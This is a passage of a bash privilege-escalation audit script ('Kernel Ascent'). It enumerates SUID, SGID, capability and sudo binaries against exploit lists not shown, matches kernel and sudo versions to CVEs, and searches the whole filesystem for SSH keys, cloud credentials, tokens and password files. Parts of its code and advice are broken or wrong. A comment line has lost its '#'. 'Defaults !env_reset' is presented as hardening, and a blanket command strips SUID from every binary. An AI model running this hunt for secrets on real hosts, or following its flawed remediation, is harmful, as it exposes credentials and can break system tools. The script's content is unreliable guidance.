	  while IFS= read -r ipaddr; do
	    printf "  %b- %s%b\n" "$BLUE" "$ipaddr" "$RESET"
	  done <<< "$ips"
	else
	  colored_kv "IP Addresses:" "None found"
	fi

	echo "+-----------------------------------------------------------------------------------+"

	# Kernel and system info (kernel version considered high risk/potential vector)
	colored_kv "Kernel Name:" "$(uname -s)"
	local kernel_v
	kernel_v="$(uname -r)"
	colored_kv "Kernel Version:" "$kernel_v"
	colored_kv "Architecture:" "$(uname -m)"

	# Check for matching Kernel CVEs (exact match only)
	local matching_kernel_cves=""
	for cve_entry in "${KERNEL_VERSIONS_CVE[@]}"; do
		IFS=':' read -r cve_id ver <<< "$cve_entry"
		if [[ "$kernel_v" == "$ver" ]]; then
			matching_kernel_cves+="$cve_id "
		fi
	done
	if [[ -n "$matching_kernel_cves" ]]; then
		colored_kv "Matching Kernel CVEs:" "${matching_kernel_cves% }"
	else
		colored_kv "Matching Kernel CVEs:" "--- None found ---"
	fi

    local distro_file="/etc/os-release"
    if [[ -f "$distro_file" ]]; then
        local pretty_name version version_id codename id_like
        pretty_name=$(grep -E '^PRETTY_NAME=' "$distro_file" | cut -d= -f2- | tr -d '"')
        version=$(grep -E '^VERSION=' "$distro_file" | cut -d= -f2- | tr -d '"')
        version_id=$(grep -E '^VERSION_ID=' "$distro_file" | cut -d= -f2- | tr -d '"')
        codename=$(grep -E '^VERSION_CODENAME=' "$distro_file" | cut -d= -f2- | tr -d '"')
        id_like=$(grep -E '^ID_LIKE=' "$distro_file" | cut -d= -f2- | tr -d '"')
        colored_kv "Distribution:" "${pretty_name:-Unknown}"
        colored_kv "Version:" "${version:-${version_id:-Unknown}}"
        colored_kv "Codename:" "${codename:-N/A}"
        colored_kv "ID Like:" "${id_like:-N/A}"
    else
        colored_kv "Distribution:" "Unknown (no /etc/os-release found)"
    fi

	# Operating System - try a best-effort read; /etc/*release flagged purple (buzzword)
	local os_info
	os_info="$(uname -o 2>/dev/null || (lsb_release -d 2>/dev/null | cut -f2-) || (cat /etc/*release 2>/dev/null | head -n1) || echo "Unknown")"
	colored_kv "Operating System:" "$os_info"

	echo "+-----------------------------------------------------------------------------------+"

	# Sudo Version - high severity (flag for urgent attention)
	local sudo_v
	if command -v sudo >/dev/null 2>&1; then
	  sudo_v="$(sudo --version 2>/dev/null | head -n1 | awk '{print $3}' || echo "sudo present")"
	else sudo_v="Not installed"
	fi
	colored_kv "Sudo Version:" "$sudo_v"

	# Check for matching Sudo CVEs
	local matching_sudo_cves=""
	if [[ "$sudo_v" != "Not installed" && "$sudo_v" != "sudo present" ]]; then
		for cve_entry in "${SUDO_VERSIONS_CVE[@]}"; do
			IFS=':' read -r cve_id ver <<< "$cve_entry"
			if [[ "$sudo_v" == "$ver" ]]; then
				matching_sudo_cves+="$cve_id "
			fi
		done
	fi
	if [[ -n "$matching_sudo_cves" ]]; then
		colored_kv "Matching Sudo CVEs:" "${matching_sudo_cves% }"
	else colored_kv "Matching Sudo CVEs:" "--- None found ---"
	fi

	colored_kv "Bash Version:" "$BASH_VERSION"
	colored_kv "Shell:" "$SHELL"
	colored_kv "Terminal:" "$TERM"

	echo "+-----------------------------------------------------------------------------------+"
	colored_kv "Enumerating Login-Capable Users:" ""
	local login_users
	login_users=$(awk -F: '!($7 ~ /(\/false$|\/nologin$)/) {print $1}' /etc/passwd | sort -u)
	if [[ -n "$login_users" ]]; then
	  printf "  %b[+] Users with valid login shells (from /etc/passwd):%b\n" "$YELLOW" "$RESET"
	  echo "$login_users" | while IFS= read -r user; do
	    printf "    %b- %s%b\n" "$PURPLE" "$user" "$RESET"
	  done
	else printf "  %b[!] No login-capable users found in /etc/passwd%b\n" "$RED" "$RESET"
	fi
	local home_users
	home_users=$(ls /home 2>/dev/null | sort -u)
	if [[ -n "$home_users" ]]; then
	  printf "  %b[+] Home directories detected (cross-check):%b\n" "$YELLOW" "$RESET"
	  echo "$home_users" | while IFS= read -r huser; do
	    printf "    %b- %s%b\n" "$BLUE" "$huser" "$RESET"
	  done
	else printf "  %b[!] No user home directories found in /home%b\n" "$GREEN" "$RESET"
	fi

	echo "+-----------------------------------------------------------------------------------+"
	colored_kv "Uptime:" "$(uptime -p)"
	colored_kv "Last Boot:" "$(who -b | awk '{print $3, $4}')"
	colored_kv "Current Date:" "$(date)"
	echo "+-----------------------------------------------------------------------------------+"
	colored_kv "Memory Info (in MB):" ""
	free -m | awk 'NR==1{printf "  %s\n",$0} NR==2{printf "  %s\n",$0}'
	echo "+-----------------------------------------------------------------------------------+"
	colored_kv "Disk Usage (/):" ""
	df -h / | awk 'NR==1{printf "  %s\n",$0} NR==2{printf "  %s\n",$0}'
	echo "+-----------------------------------------------------------------------------------+"
	colored_kv "Environment Variables:" ""
	colored_kv "Current Directory (PWD):" "$PWD"
	colored_kv "Home Directory (HOME):" "$HOME"
	colored_kv "Shell (SHELL):" "$SHELL"
	colored_kv "Terminal (TERM):" "$TERM"
	colored_kv "PATH Variable:" "$PATH"
	echo "====================================================================================="
}

# ---------------------------
# Checking for SUDO, SUID, SGID, and Capability Permissions.
# ---------------------------
check_privileged_binaries() {
    print_heading "CHECKING FOR SUID, SGID, SUDO, AND FILE CAPABILITIES"

    # SUID BINARIES
    echo -e "${RED}[+] Searching for SUID binaries in the System${RESET}"
    suid_raw=$(find / -perm -u=s -type f -ls 2>/dev/null)
    if [[ -n "$suid_raw" ]]; then
        echo "$suid_raw"
    else
        echo -e "${GREEN}[!] No SUID binaries found${RESET}"
    fi

    echo -e "\n${RED}[+] SUID binaries having Public Exploits${RESET}"
    suid_match=0
    while IFS= read -r line; do
        bin_path=$(echo "$line" | awk '{print $NF}')
        bname=$(basename "$bin_path")
        if printf "%s\n" "${SUID_BINARIES[@]}" | grep -Fxq "$bname"; then
            ((suid_match++))
            echo -e "${YELLOW}$line${RESET}"
            if [[ -n "${SUID_EXPLOITS[$bname]}" ]]; then
                echo -e "   ${RED}Exploit available for ${bname}:${RESET}"
                printf "%b" "${SUID_EXPLOITS[$bname]}" | sed 's/^/        /'
                echo
            else
                echo -e "   ${BLUE}(No exploit available) !!! ${RESET}"
                echo
            fi
        fi
    done <<< "$suid_raw"
    [[ "$suid_match" -eq 0 ]] && echo -e "${GREEN}[!] No matching SUID binaries found${RESET}"

    # SGID BINARIES
    echo -e "\n${RED}[+] Searching for SGID binaries in the system${RESET}"
    sgid_raw=$(find / -perm -g=s -type f -ls 2>/dev/null)
    if [[ -n "$sgid_raw" ]]; then
        echo "$sgid_raw"
    else
        echo -e "${GREEN}[!] No SGID binaries found${RESET}"
    fi
    echo -e "\n${RED}[+] SGID binaries that match predefined list${RESET}"
    sgid_match=0
    while IFS= read -r line; do
        bin_path=$(echo "$line" | awk '{print $NF}')
        bname=$(basename "$bin_path")
        if printf "%s\n" "${SGID_BINARY[@]}" | grep -Fxq "$bname"; then
            ((sgid_match++))
            echo -e "${BLUE}$line${RESET}"
            if [[ -n "${SUID_EXPLOITS[$bname]}" ]]; then
                echo -e "   ${RED}Exploit available for ${bname}:${RESET}"
                printf "%b" "${SUID_EXPLOITS[$bname]}" | sed 's/^/        /'
                echo
            else
                echo -e "   ---> ${BLUE}(No exploit available) !!! ${RESET}"
                echo
            fi
        fi
    done <<< "$sgid_raw"
    [[ "$sgid_match" -eq 0 ]] && echo -e "${GREEN}[!] No matching SGID binaries found${RESET}"

    # CAPABILITIES
    echo -e "\n${RED}[+] Searching for binaries with capabilities${RESET}"
    cap_raw=$(getcap -r / 2>/dev/null)
    if [[ -n "$cap_raw" ]]; then
        echo "$cap_raw"
    else
        echo -e "${GREEN}[!] No binaries with capabilities found${RESET}"
    fi
    echo -e "\n${RED}[+] Capability binaries that match predefined list${RESET}"
    cap_match=0
    while IFS= read -r line; do
        bin_path=$(echo "$line" | cut -d= -f1 | xargs)
        bname=$(basename "$bin_path")
        if printf "%s\n" "${CAPABILITIES[@]}" | grep -Fxq "$bname"; then
            ((cap_match++))
            echo -e "${PURPLE}$line${RESET}"
            if [[ -n "${CAPABILITIES_EXPLOITS[$bname]}" ]]; then
                echo -e "   ${RED}Exploit available for ${bname}:${RESET}"
                printf "%b" "${CAPABILITIES_EXPLOITS[$bname]}" | sed 's/^/        /'
                echo
            else
                echo -e "   ---> ${BLUE}(No exploit available) !!! ${RESET}"
                echo
            fi
        fi
    done <<< "$cap_raw"
    [[ "$cap_match" -eq 0 ]] && echo -e "${GREEN}[!] No matching capability binaries found${RESET}"

    # SUDO -L
    echo -e "\n${RED}[+] Searching for SUDO binaries in the system that match predefined list${RESET}"
    sudo_raw=$(sudo -n -l 2>/dev/null)
    if [[ $? -ne 0 ]]; then
        echo -e "${GREEN}[!] Cannot run sudo -l without password${RESET}\n"
        return
    fi
    echo -e "  Allowed sudo commands:"
    echo "$sudo_raw" | sed 's/^/    /'
    echo -e "\n  Matched SUDO binaries:"
    sudo_match=0
    while read -r line; do
        cmd=$(echo "$line" | awk '{print $NF}')
        bname=$(basename "$cmd")
        if printf "%s\n" "${SUDO_BINARIES[@]}" | grep -Fxq "$bname"; then
            ((sudo_match++))
            echo -e "${YELLOW}$line${RESET}"
            if [[ -n "${SUDO_EXPLOITS[$bname]}" ]]; then
                echo -e "   ${RED}Exploit available for ${bname}:${RESET}"
                printf "%b" "${SUDO_EXPLOITS[$bname]}" | sed 's/^/        /'
                echo
            else
                echo -e "   ---> ${BLUE}(No exploit available) !!! ${RESET}"
                echo
            fi
        fi
    done <<< "$(echo "$sudo_raw" | grep -E '(/|ALL)')"
    [[ "$sudo_match" -eq 0 ]] && echo -e "  ${GREEN}[!] No matching sudo binaries found${RESET}"
}

# ---------------------------
# Checking for abnormal file ownership or permissions across the system
# ---------------------------
check_abnormal_permissions() {
    print_heading "CHECKING FOR ABNORMAL FILE OWNERSHIP AND PERMISSIONS"
    local current_user=$(whoami)
    local current_uid=$(id -u)
    local dirs=( /etc /usr /bin /sbin /usr/local /opt /home /var /root /srv)

    # 1. Files/Dirs owned by current user (unexpected ownership in system directories)
    printf "%b%s%b\n" "$RED" "[1] Files/Directories owned by '${current_user}' in System." "$RESET"
    local found_ownership=0
    for dir in "${dirs[@]}"; do
        [[ -d "$dir" ]] || continue
        while IFS= read -r -d '' file; do
            if [[ -n "$file" ]]; then
                ((found_ownership++))
                if [[ $found_ownership -eq 1 ]]; then
                    printf "%b%-11s %-6s %-10s %-10s %-10s %s%b\n" "$YELLOW" "Permissions" "Links" "Owner" "Group" "Size" "Path" "$RESET"
                    printf "%b%-11s %-6s %-10s %-10s %-10s %s%b\n" "$YELLOW" "-----------" "-----" "-----" "-----" "----" "----" "$RESET"
                fi
                if stat_out=$(stat -c "%A %h %U %G %s %y %n" -- "$file" 2>/dev/null); then
                    perms=$(echo "$stat_out" | awk '{print $1}')
                    links=$(echo "$stat_out" | awk '{print $2}')
                    owner=$(echo "$stat_out" | awk '{print $3}')
                    group=$(echo "$stat_out" | awk '{print $4}')
                    size=$(echo "$stat_out" | awk '{print $5}')
                    date=$(echo "$stat_out" | awk '{print $6, $7}')
                    path=$(echo "$stat_out" | awk '{for(i=8;i<=NF;i++) printf "%s ", $i; print ""}' | sed 's/ *$//')

                    local color="$GREEN"
                    if [[ "$perms" =~ ^d ]]; then color="$BLUE"     # Directories in blue
                    elif [[ "$perms" =~ ^l ]]; then color="$CYAN"   # Symlinks in cyan
                    fi

                    if [[ "$perms" =~ .*w.* && "$perms" =~ ^- ]]; then
                        if [[ "$perms" =~ ....w....$ ]]; then color="$RED_ON_YELLOW"   # World writable files - high risk
                        elif [[ "$perms" =~ ......w..$ ]]; then color="$RED"           # Group writable files - medium risk
                        fi
                    fi

                    printf "%b%-11s %-6s %-10s %-10s %-10s %b%s %s%b\n" \
                        "$color" "$perms" "$links" "$owner" "$group" "$size" \
                        "$YELLOW" "$date" "$path" "$RESET"
                fi
            fi
        done < <(find "$dir" -xdev -user "$current_user" -print0 2>/dev/null)
    done
    if [[ $found_ownership -eq 0 ]]; then
        printf "%b[!] No files owned by '%s' found in system directories.%b\n" "$GREEN" "$current_user" "$RESET"
    fi

    # 2. World-writable files/directories (high risk)
    printf "\n%b%s%b\n" "$RED" "[2] World-Writable files or directories accessable to the '${current_user}'" "$RESET"
    local found_world_writable=0
    for dir in "${dirs[@]}"; do
        [[ -d "$dir" ]] || continue
        while IFS= read -r -d '' file; do
            if [[ -n "$file" ]]; then
                ((found_world_writable++))
                if [[ $found_world_writable -eq 1 ]]; then
                    printf "%b%-11s %-6s %-10s %-10s %-10s %s%b\n" "$YELLOW" "Permissions" "Links" "Owner" "Group" "Size" "Path" "$RESET"
                    printf "%b%-11s %-6s %-10s %-10s %-10s %s%b\n" "$YELLOW" "-----------" "-----" "-----" "-----" "----" "----" "$RESET"
                fi

                if stat_out=$(stat -c "%A %h %U %G %s %y %n" -- "$file" 2>/dev/null); then
                    perms=$(echo "$stat_out" | awk '{print $1}')
                    links=$(echo "$stat_out" | awk '{print $2}')
                    owner=$(echo "$stat_out" | awk '{print $3}')
                    group=$(echo "$stat_out" | awk '{print $4}')
                    size=$(echo "$stat_out" | awk '{print $5}')
                    date=$(echo "$stat_out" | awk '{print $6, $7}')
                    path=$(echo "$stat_out" | awk '{for(i=8;i<=NF;i++) printf "%s ", $i; print ""}' | sed 's/ *$//')

                    local color="$RED"
                    if [[ "$perms" =~ ^d ]]; then color="$RED"   # World writable directory - very dangerous
                    fi

                    printf "%b%-11s %-6s %-10s %-10s %-10s %b%s %s%b\n" \
                        "$color" "$perms" "$links" "$owner" "$group" "$size" \
                        "$YELLOW" "$date" "$path" "$RESET"
                fi
            fi
        done < <(find "$dir" -xdev -perm -0002 ! -type l -print0 2>/dev/null)
    done

    if [[ $found_world_writable -eq 0 ]]; then
        printf "%b[!] No world-writable files found in system directories.%b\n" "$GREEN" "$RESET"
    fi

    # 3. Files/directories owned or with permissions by groups
    printf "\n%b%s%b\n" "$RED" "[3] Files/Directories owned or with permissions by groups (excluding /home)" "$RESET"
    local user_groups=($(id -Gn "$current_user"))
    local found_group_related=0
    for dir in /etc /usr /bin /sbin /usr/local /opt /var /root; do
        [[ -d "$dir" ]] || continue
        for group in "${user_groups[@]}"; do
            while IFS= read -r -d '' file; do
                if [[ -n "$file" ]]; then
                    ((found_group_related++))
                    if [[ $found_group_related -eq 1 ]]; then
                        printf "%b%-11s %-6s %-10s %-10s %-10s %s%b\n" "$YELLOW" "Permissions" "Links" "Owner" "Group" "Size" "Path" "$RESET"
                        printf "%b%-11s %-6s %-10s %-10s %-10s %s%b\n" "$YELLOW" "-----------" "-----" "-----" "-----" "----" "----" "$RESET"
                    fi

                    if stat_out=$(stat -c "%A %h %U %G %s %y %n" -- "$file" 2>/dev/null); then
                        perms=$(echo "$stat_out" | awk '{print $1}')
                        links=$(echo "$stat_out" | awk '{print $2}')
                        owner=$(echo "$stat_out" | awk '{print $3}')
                        group=$(echo "$stat_out" | awk '{print $4}')
                        size=$(echo "$stat_out" | awk '{print $5}')
                        date=$(echo "$stat_out" | awk '{print $6, $7}')
                        path=$(echo "$stat_out" | awk '{for(i=8;i<=NF;i++) printf "%s ", $i; print ""}' | sed 's/ *$//')

                        local color="$RED"
                        if [[ "$perms" =~ ^d ]]; then color="$RED"    Group-related directory in system area
                        fi

                        printf "%b%-11s %-6s %-10s %-10s %-10s %b%s %s%b\n" \
                            "$color" "$perms" "$links" "$owner" "$group" "$size" \
                            "$YELLOW" "$date" "$path" "$RESET"
                    fi
                fi
            done < <(find "$dir" -xdev -group "$group" -perm -0020 ! -perm -0002 ! -type l -print0 2>/dev/null)
        done
    done
    if [[ $found_group_related -eq 0 ]]; then
        printf "%b[!] No files/directories owned or with permissions by groups of '%s' found in system directories.%b\n" "$GREEN" "$current_user" "$RESET"
    fi

    # 4. Files with no owner or no group (orphaned files)
    printf "\n%b%s%b\n" "$RED" "[4] Files with no Owner or no Group (orphaned files):" "$RESET"
    local found_orphaned=0
    for dir in "${dirs[@]}"; do
        [[ -d "$dir" ]] || continue
        while IFS= read -r -d '' file; do
            if [[ -n "$file" ]]; then
                ((found_orphaned++))
                if [[ $found_orphaned -eq 1 ]]; then
                    printf "%b%-11s %-6s %-10s %-10s %-10s %s%b\n" "$YELLOW" "Permissions" "Links" "Owner" "Group" "Size" "Path" "$RESET"
                    printf "%b%-11s %-6s %-10s %-10s %-10s %s%b\n" "$YELLOW" "-----------" "-----" "-----" "-----" "----" "----" "$RESET"
                fi

                if stat_out=$(stat -c "%A %h %U %G %s %y %n" -- "$file" 2>/dev/null); then
                    perms=$(echo "$stat_out" | awk '{print $1}')
                    links=$(echo "$stat_out" | awk '{print $2}')
                    owner=$(echo "$stat_out" | awk '{print $3}')
                    group=$(echo "$stat_out" | awk '{print $4}')
                    size=$(echo "$stat_out" | awk '{print $5}')
                    date=$(echo "$stat_out" | awk '{print $6, $7}')
                    path=$(echo "$stat_out" | awk '{for(i=8;i<=NF;i++) printf "%s ", $i; print ""}' | sed 's/ *$//')

                    local color="$YELLOW"
                    printf "%b%-11s %-6s %-10s %-10s %-10s %b%s %s%b\n" \
                        "$color" "$perms" "$links" "$owner" "$group" "$size" \
                        "$YELLOW" "$date" "$path" "$RESET"
                fi
            fi
        done < <(find "$dir" -xdev \( -nouser -o -nogroup \) -print0 2>/dev/null)
    done

    if [[ $found_orphaned -eq 0 ]]; then
        printf "%b[!] No orphaned files (no owner or no group) found.%b\n\n" "$GREEN" "$RESET"
    fi
    echo "====================================================================================="
}

# ---------------------------
# Search special files by regex patterns across the system
# ---------------------------
search_special_files_by_regex() {
    print_heading "SEARCHING SPECIAL FILES IN THE SYSTEM BY REGEX"
    local CROSS_MOUNTS=false
    local patterns=(
        '.*(/|^)(id_rsa|id_dsa|id_ed25519)(\.backup|)?$'
        '.*\.(pem|key|p12|pfx)$'
        '.*(secret|credential|credentials|keyrings|passwd|password).*'
        '.*(\.env|\.env\.)$'
        '.*(config.*(secret|password)|.*secret.*config).*'
        '.*\.(sql|db|sqlite|dump)$'
        '.*(backup|bak|old|~|zip)$'
        '.*(aws|credentials|.aws/credentials)$'
        '.*(id_rsa\.pub|\.ssh/authorized_keys)$'
        '.*(.*token.*|.*jwt.*)'
    )

    get_color_for_pattern() {
        local filepath="$1"
        if [[ "$filepath" =~ (id_rsa|id_dsa|id_ed25519|\.pem|\.key|\.p12|\.pfx|credentials|aws|token|jwt) ]]; then
            printf "%s" "$RED_ON_YELLOW"
        elif [[ "$filepath" =~ (password|passwd|secret|credential) ]]; then
            printf "%s" "$RED"
        elif [[ "$filepath" =~ (\.env|\.sql|\.db|dump) ]]; then
            printf "%s" "$YELLOW"
        elif [[ "$filepath" =~ (backup|bak|old|~|\.zip) ]]; then
            printf "%s" "$BLUE"
        else
            printf "%s" "$GREEN"
        fi
    }

    local xdev_flag
    if $CROSS_MOUNTS; then xdev_flag=()
    else xdev_flag=(-xdev)
    fi
    declare -A result_map=()
    local pat d find_regex
    for pat in "${patterns[@]}"; do
        while IFS= read -r -d '' d; do
            result_map["$d"]="$pat"
        done < <(find / "${xdev_flag[@]}" -regextype posix-extended -type f -regex ".*${pat}" -printf '%p\0' 2>/dev/null)
    done
    if ((${#result_map[@]} == 0)); then
        printf "%b[!] No files matched the provided patterns.%b\n" "$GREEN" "$RESET"
        echo "====================================================================================="
        return
    fi
    printf "\n%b%s%b\n" "$RED" "Matched files (deduped):" "$RESET"
    local count=0
    for filepath in "${!result_map[@]}"; do
        ((count++))
        local matched_pattern="${result_map[$filepath]}"
        local color
        color=$(get_color_for_pattern "$filepath")
        if IFS=' ' read -r perms links owner group size date_time filename <<< "$(stat -c '%A %h %U %G %s %y %n' -- "$filepath" 2>/dev/null)"; then
            printf "  %b%-10s %4s %-10s %-10s %6s %-12s %s%b\n" "$color" "$perms" "$links" "$owner" "$group" "$size" "$date_time" "$filename" "$RESET"
        else
            printf "  %b%s%b\n" "$color" "$filepath" "$RESET"
        fi
    done
    printf "\n%b[+] Total matched files:%b %d\n" "$YELLOW" "$RESET" "$count"
    echo "====================================================================================="
}

# ---------------------------
# PDF Report Generation Function (Built-in Tools Only)
# ---------------------------
generate_pdf_report() {
    local report_file="$1"
    local temp_dir=$(mktemp -d)
    local temp_report="${temp_dir}/report.txt"
    print_heading "GENERATING SECURITY REPORT: $report_file"

    # Create comprehensive report with built-in tools only
    {
        echo "KERNEL ASCENT - PRIVILEGE ESCALATION AUDIT REPORT"
        echo "=================================================="
        echo "Generated on: $(date)"
        echo "System: $(hostname) - $(uname -s) $(uname -r)"
        echo "User: $(whoami) (UID: $(id -u))"
        echo "Audit Scope: Privilege Escalation Vectors & System Hardening"
        echo "=================================================="
        echo ""
        echo "1. EXECUTIVE SUMMARY"
        echo "==================="
        generate_executive_summary
        echo ""
        echo "2. CRITICAL FINDINGS"
        echo "==================="
        generate_critical_findings
        echo ""
        echo "3. DETAILED SYSTEM ANALYSIS"
        echo "=========================="
        echo "3.1 BASIC SYSTEM INFORMATION"
        echo "---------------------------"
        print_basic_system_info | sed 's/\x1b\[[0-9;]*m//g'
        echo ""
        echo "3.2 PRIVILEGED BINARIES AUDIT"
        echo "-----------------------------"
        check_privileged_binaries | sed 's/\x1b\[[0-9;]*m//g'
        echo ""
        echo "3.3 FILE PERMISSIONS AUDIT"
        echo "--------------------------"
        check_abnormal_permissions | sed 's/\x1b\[[0-9;]*m//g'
        echo ""
        echo "3.4 SENSITIVE FILE SEARCH"
        echo "-------------------------"
        search_special_files_by_regex | sed 's/\x1b\[[0-9;]*m//g'
        echo ""
        echo "4. SECURITY RECOMMENDATIONS & REMEDIATION"
        echo "========================================="
        generate_security_recommendations
        echo ""
        echo "5. PRACTICAL PREVENTION GUIDE"
        echo "============================="
        generate_prevention_guide
        echo ""
        echo "6. APPENDIX"
        echo "==========="
        generate_appendix
        echo ""
        echo "END OF REPORT"
        echo "Generated by Kernel Ascent - $(date)"
    } > "$temp_report"

    echo -e "${BLUE}[+] Generating a security report...${RESET}"
    local report_generated=false

    # Method 1: Try using enscript + ps2pdf (common on many systems)
    if command -v enscript >/dev/null 2>&1 && command -v ps2pdf >/dev/null 2>&1; then
        echo -e "${YELLOW}[+] Using enscript + ps2pdf for PDF generation${RESET}"
        if enscript -B -p "${temp_dir}/report.ps" \
                    --header="Kernel Ascent Security Report||Page $% of $=" \
                    --font="Courier-Bold10" \
                    --margins=50:50:50:50 \
                    "$temp_report" 2>/dev/null && \
           ps2pdf "${temp_dir}/report.ps" "$report_file" 2>/dev/null; then
            report_generated=true
        fi
    fi

    # Method 2: Try using groff (usually available)
    if [[ "$report_generated" == false ]] && command -v groff >/dev/null 2>&1; then
        echo -e "${YELLOW}[+] Using groff for document generation${RESET}"
        if groff -T ps -man "$temp_report" 2>/dev/null | ps2pdf - "$report_file" 2>/dev/null; then
            report_generated=true
        fi
    fi

    # Method 3: Try using a2ps
    if [[ "$report_generated" == false ]] && command -v a2ps >/dev/null 2>&1 && command -v ps2pdf >/dev/null 2>&1; then
        echo -e "${YELLOW}[+] Using a2ps for document generation${RESET}"
        if a2ps -1 -o "${temp_dir}/report.ps" "$temp_report" 2>/dev/null && \
           ps2pdf "${temp_dir}/report.ps" "$report_file" 2>/dev/null; then
            report_generated=true
        fi
    fi

    # Final fallback: Create a compressed text report
    if [[ "$report_generated" == false ]]; then
        echo -e "${YELLOW}[!] PDF generation tools not available, creating compressed text report${RESET}"
        local text_report="${report_file%.*}.txt.gz"
        gzip -c "$temp_report" > "$text_report"
        report_file="$text_report"
        echo -e "${GREEN}[+] Text report generated: $report_file${RESET}"
    else
        echo -e "${GREEN}[+] PDF report successfully generated: $report_file${RESET}"

        # Add report statistics
        echo -e "${BLUE}[+] Report Statistics:${RESET}"
        local suid_count=$(grep -c "SUID binaries found" "$temp_report" 2>/dev/null || echo "0")
        local world_writable=$(grep -c "World-writable" "$temp_report" 2>/dev/null || echo "0")
        local sensitive_files=$(grep -c "Total matched files" "$temp_report" 2>/dev/null | awk '{print $NF}' || echo "0")

        echo -e "    - Critical findings: $(grep -c "HIGH RISK" "$temp_report" 2>/dev/null || echo "0")"
        echo -e "    - SUID binaries: $suid_count"
        echo -e "    - World-writable files: $world_writable"
        echo -e "    - Sensitive files found: $sensitive_files"
    fi
    rm -rf "$temp_dir"
    if [[ -f "$report_file" ]]; then
        echo -e "${GREEN}[+] Report verification: SUCCESS${RESET}"
        return 0
    else
        echo -e "${RED}[!] Error: Report file was not created${RESET}"
        return 1
    fi
}

# ---------------------------
# Executive Summary
# ---------------------------
generate_executive_summary() {
    local current_user=$(whoami)
    local kernel_v=$(uname -r)
    local sudo_v=$(sudo --version 2>/dev/null | head -n1 | awk '{print $3}' || echo "Not installed")
    echo "System Overview:"
    echo "  - Current User: $current_user"
    echo "  - Kernel Version: $kernel_v"
    echo "  - Sudo Version: $sudo_v"
    echo "  - Assessment Date: $(date)"
    echo ""

    # Count high-risk items
    echo "Risk Assessment Summary:"
    local suid_count=$(find / -perm -4000 -type f 2>/dev/null | wc -l)
    local world_writable=$(find / -perm -0002 ! -type l 2>/dev/null | wc -l)
    local user_owned_system=$(find /etc /usr /bin /sbin -user "$current_user" 2>/dev/null | wc -l)
    echo "  - SUID Binaries: $suid_count (High risk if exploitable)"
    echo "  - World-writable Files: $world_writable (Critical risk)"
    echo "  - User-owned System Files: $user_owned_system (Medium risk)"
    echo ""

    echo "Overall Risk Level:"
    if [[ $world_writable -gt 10 ]] || [[ $suid_count -gt 50 ]]; then
        echo "     HIGH - Immediate action required"
    elif [[ $world_writable -gt 5 ]] || [[ $suid_count -gt 30 ]]; then
        echo "     MEDIUM - Security improvements needed"
    else
        echo "     LOW - System appears reasonably secure"
    fi
}

# ---------------------------
# Critical Findings
# ---------------------------
generate_critical_findings() {
    echo "IMMEDIATE ATTENTION REQUIRED:"
    echo ""

    # Check for critical CVEs
    local kernel_v=$(uname -r)
    for cve_entry in "${KERNEL_VERSIONS_CVE[@]}"; do
        IFS=':' read -r cve_id ver <<< "$cve_entry"
        if [[ "$kernel_v" == "$ver" ]]; then
            echo "   CRITICAL: Kernel $kernel_v vulnerable to $cve_id"
            echo "   Action: Update kernel immediately"
            echo "   Command: sudo apt update && sudo apt upgrade linux-image-$(uname -r)"
            echo ""
        fi
    done

    # Check sudo version
    local sudo_v=$(sudo --version 2>/dev/null | head -n1 | awk '{print $3}')
    for cve_entry in "${SUDO_VERSIONS_CVE[@]}"; do
        IFS=':' read -r cve_id ver <<< "$cve_entry"
        if [[ "$sudo_v" == "$ver" ]]; then
            echo "   CRITICAL: Sudo $sudo_v vulnerable to $cve_id"
            echo "   Action: Update sudo immediately"
            echo "   Command: sudo apt update && sudo apt install sudo"
            echo ""
        fi
    done

    # Check for dangerous SUID binaries
    local dangerous_suid=("bash" "find" "vim" "nmap" "more" "less" "nano")
    for binary in "${dangerous_suid[@]}"; do
        if find / -perm -4000 -name "$binary" 2>/dev/null | grep -q .; then
            echo "   HIGH RISK: Dangerous SUID binary found - $binary"
            echo "   Action: Remove SUID bit or restrict access"
            echo "   Command: sudo chmod u-s $(which $binary 2>/dev/null)"
            echo ""
        fi
    done

    # Check world-writable system files
    local critical_dirs=("/etc" "/bin" "/sbin" "/usr/bin" "/usr/sbin")
    for dir in "${critical_dirs[@]}"; do
        local ww_files=$(find "$dir" -perm -0002 ! -type l 2>/dev/null | head -5)
        if [[ -n "$ww_files" ]]; then
            echo "   CRITICAL: World-writable files in $dir"
            echo "   Files: $ww_files"
            echo "   Action: Remove world-writable permissions"
            echo "   Command: sudo chmod o-w <file>"
            echo ""
        fi
    done
}

# ---------------------------
# Security Recommendations
# ---------------------------
generate_security_recommendations() {
    echo "4.1 IMMEDIATE ACTIONS (CRITICAL)"
    echo "-------------------------------"
    echo "  Update vulnerable software (kernel, sudo)"
    echo "  Remove unnecessary SUID/SGID permissions"
    echo "  Secure world-writable files and directories"
    echo "  Review and restrict sudo access"
    echo ""

    echo "4.2 FILE SYSTEM HARDENING"
    echo "------------------------"
    echo "  Remove SUID from non-essential binaries:"
    echo "  sudo find / -perm -4000 -exec chmod u-s {} \;"
    echo ""
    echo "  Remove world-writable permissions:"
    echo "  sudo find / -perm -0002 ! -type l -exec chmod o-w {} \;"
    echo ""
    echo "  Set strict permissions on sensitive directories:"
    echo "  sudo chmod 755 /bin /sbin /usr/bin /usr/sbin"
    echo "  sudo chmod 644 /etc/passwd /etc/group"
    echo "  sudo chmod 600 /etc/shadow /etc/gshadow"
    echo ""

    echo "4.3 SUDO HARDENING"
    echo "-----------------"
    echo "  Implement least privilege in sudoers:"
    echo "  sudo visudo"
    echo "    Add: username ALL=(ALL) /usr/bin/apt, /usr/bin/systemctl"
    echo ""
    echo "  Disable dangerous sudo features:"
    echo "  Defaults !env_reset"
    echo "  Defaults secure_path=\"/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\""
    echo ""

    echo "4.4 KERNEL & SYSTEM UPDATES"
    echo "--------------------------"
    echo "  Regular update commands:"
    echo "  Debian/Ubuntu: sudo apt update && sudo apt upgrade"
    echo "  RedHat/CentOS: sudo yum update || sudo dnf update"
    echo "  Arch: sudo pacman -Syu"
    echo ""
}

# ---------------------------
# Practical Prevention Guide
# ---------------------------
generate_prevention_guide() {
    echo "5.1 PRIVILEGE ESCALATION PREVENTION"
    echo "----------------------------------"
    echo "SUID/SGID Protection:"
    echo "  Regular audit: find / -perm -4000 -o -perm -2000 2>/dev/null"
    echo "  Remove unnecessary: chmod u-s /path/to/binary"
    echo "  Prevent future: chmod 0755 /path/to/binary"
    echo ""

    echo "Sudo Hardening:"
    echo "  Review sudo access: sudo -l"
    echo "  Edit sudoers safely: sudo visudo"
    echo "  Use secure defaults:"
    echo "    Defaults timestamp_timeout=15"
